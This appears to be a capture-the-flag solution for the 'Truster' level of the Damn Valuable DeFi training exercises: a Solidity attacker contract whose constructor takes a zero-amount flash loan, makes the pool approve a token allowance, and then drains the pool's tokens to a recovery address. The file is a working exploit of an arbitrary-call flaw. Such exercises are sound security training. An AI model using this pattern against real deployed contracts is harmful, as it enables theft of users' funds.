// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {TrusterLenderPool} from "../../src/truster/TrusterLenderPool.sol";

// ONE transaction: deploying this contract; its constructor does it all
contract TrusterAttacker {
    constructor(TrusterLenderPool pool, DamnValuableToken token,
                address recovery, uint256 amount) {
        bytes memory data =
            abi.encodeCall(token.approve, (address(this), amount));
        pool.flashLoan(0, address(this), address(token), data);
        token.transferFrom(address(pool), recovery, amount);
    }
}
